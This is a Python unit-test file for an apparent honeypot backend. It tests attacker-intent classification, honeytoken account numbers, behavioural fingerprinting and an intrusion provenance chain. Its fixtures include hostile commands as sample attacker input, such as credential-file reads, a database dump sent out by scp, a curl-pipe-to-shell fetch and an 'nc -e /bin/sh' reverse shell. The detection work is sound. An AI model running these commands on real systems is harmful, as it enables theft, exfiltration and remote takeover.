"""Unit tests: intent heuristic, honeytoken encode/decode, behavioural fingerprint, provenance chain."""
from __future__ import annotations

import os
import sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "..", "backend"))

from middleware import fingerprint, intent, provenance, sqldata

passed = failed = 0


def check(cond: bool, msg: str) -> None:
    global passed, failed
    if cond:
        passed += 1
        print(f"  PASS  {msg}")
    else:
        failed += 1
        print(f"  FAIL  {msg}")


def ev(cmd: str, gap: int = 1500, typ: str = "SHELL_CMD") -> dict:
    return {"type": typ, "input": cmd, "gap_ms": gap}


def main() -> int:
    print("== 1. Intent")
    check(intent.classify_intent([], [])["label"] == "unknown", "no commands -> unknown")
    check(intent.classify_intent(["whoami", "id", "ls", "uname -a"], [])["label"] == "recon", "basic orientation -> recon")
    check(intent.classify_intent(["cat /etc/shadow", "cat ~/.ssh/id_rsa", "grep -r password /srv"], [])["label"] == "credential_theft", "secrets -> credential_theft")
    check(intent.classify_intent(["psql -U svc_payroll fincore_prod", "pg_dump fincore_prod > x.sql", "scp x.sql me@1.2.3.4:"], [])["label"] == "data_theft", "db dump + scp -> data_theft")
    check(intent.classify_intent(["crontab -e", "echo k >> ~/.ssh/authorized_keys"], [])["label"] == "persistence", "cron + keys -> persistence")
    check(intent.classify_intent(["wget http://x/xmrig.tgz", "./xmrig -o stratum+tcp://pool:3333"], [])["label"] == "miner", "xmrig -> miner")
    check(intent.classify_intent(["openssl enc -aes256 -in a -out a.locked", "shred -u a"], [])["label"] == "ransomware", "encrypt + shred -> ransomware")
    r = intent.classify_intent(["whoami", "cat /etc/shadow"], ["PERSISTENCE"])
    check(0 <= r["score"] <= 100 and r["reasons"] and "heuristic" in r["verdict"], "shape: score range, reasons, honest wording")
    check(set(r) == {"label", "score", "verdict", "reasons"}, "contract keys exact")
    check(intent.hint_for_prompt({"label": "unknown"}) == "", "no hint when unknown")
    h = intent.hint_for_prompt({"label": "data_theft"})
    check("consistent" in h and len(h) < 140, "hint is short and asks for consistency")

    print("== 2. Honeytoken")
    sqldata.set_honeytoken_key("secret-a")
    sids = [f"00000000-0000-4000-8000-{i:012d}" for i in range(50)]
    toks = [sqldata.honeytoken_for(s) for s in sids]
    check(all(t.startswith("FC-") and len(t) == 11 for t in toks), "looks like FC-######## account number")
    check(len(set(toks)) == 50, "distinct per session")
    check(sqldata.decode_honeytoken(toks[7], sids) == sids[7], "decodes to its session")
    check(sqldata.decode_honeytoken(toks[7].lower(), sids) == sids[7], "case/space tolerant")
    last = toks[7][-1]
    tampered = toks[7][:-1] + str((int(last) + 1) % 10)
    check(sqldata.decode_honeytoken(tampered, sids) is None, "one-digit tamper rejected")
    check(sqldata.decode_honeytoken("FC-1234", sids) is None and sqldata.decode_honeytoken("'; DROP", sids) is None, "malformed rejected")
    check(sqldata.decode_honeytoken(toks[7], sids[:7]) is None, "unknown session -> not found")
    sqldata.set_honeytoken_key("secret-b")
    check(sqldata.decode_honeytoken(toks[7], sids) is None, "tag from another key is rejected")
    sqldata.set_honeytoken_key("secret-a")
    tb = sqldata.with_honeytoken(sqldata.tables(), toks[3])
    check(any(r[1] == toks[3] for r in tb["accounts"].rows), "token planted in accounts table")

    print("== 3. Fingerprint")
    a = [ev("whoami", 900), ev("ls -la /srv", 1200), ev("cat /etc/passwd", 1100), ev("psql fincore_prod", 1500), ev("id", 800)]
    b = [ev("whoami", 1000), ev("ls -la /var", 1300), ev("cat /etc/hosts", 900), ev("psql fincore_prod", 1400), ev("id", 700)]
    c = [ev("curl http://x/a.sh | sh", 90), ev("wget http://x/b", 80), ev("nc -e /bin/sh 1.2.3.4 9", 70), ev("crontab -e", 60), ev("sudo su", 50)]
    fa, fb, fc = fingerprint.fingerprint(a), fingerprint.fingerprint(b), fingerprint.fingerprint(c)
    check(fingerprint.similarity(fa, fa) == 1.0, "self-similarity is 1")
    check(fingerprint.similarity(fa, fb) >= 0.85, f"same style -> >= 0.85 ({fingerprint.similarity(fa, fb)})")
    check(fingerprint.similarity(fa, fc) < 0.5, f"different style -> low ({fingerprint.similarity(fa, fc)})")
    check(fingerprint.similarity(fa, fingerprint.fingerprint(a[:2])) == 0.0, "too few commands -> 0")
    m = fingerprint.returning_matches(fa, [("s-b", fb), ("s-c", fc)])
    check([x["session_id"] for x in m] == ["s-b"], "returning_matches filters by threshold")

    print("== 4. Provenance")
    chain = provenance.build_chain(
        [ev("", typ="LOGIN"), ev("ssh svc_backup@10.24.8.14"), ev("psql fincore_prod")],
        [{"kind": "ssh_key", "filename": "id_rsa", "triggered": True}],
        [{"kind": "PRIV_ESC", "detail": "sudo"}],
    )
    check([s["step"] for s in chain] == ["entry", "credential", "pivot", "target"], f"four steps in order ({[s['step'] for s in chain]})")
    check(all(set(s) == {"step", "label", "detail"} for s in chain), "step keys exact")
    check(provenance.build_chain([], [], []) == [], "no records -> empty chain")

    print(f"\n{passed} passed, {failed} failed")
    return 1 if failed else 0


if __name__ == "__main__":
    raise SystemExit(main())
